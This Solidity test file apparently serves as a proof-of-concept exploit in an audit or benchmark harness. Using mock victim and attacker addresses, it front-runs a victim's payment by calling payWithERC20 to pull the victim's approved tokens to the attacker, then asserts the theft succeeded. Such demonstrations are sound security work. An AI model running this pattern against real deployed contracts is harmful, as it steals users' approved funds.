// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L04_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);
    uint256 internal constant AMOUNT = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _prepareVictim();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _frontRun();

        assertEq(mockToken.balanceOf(VICTIM), 0, "victim did not lose tokens");
        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not gain tokens");
    }

    function _prepareVictim() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, AMOUNT);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }

    function _frontRun() private {
        // Attacker pre-empts the victim's legitimate payment by redirecting the fee.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        // Victim's legitimate create-agent payment can no longer succeed.
        vm.prank(VICTIM);
        vm.expectRevert();
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }
}
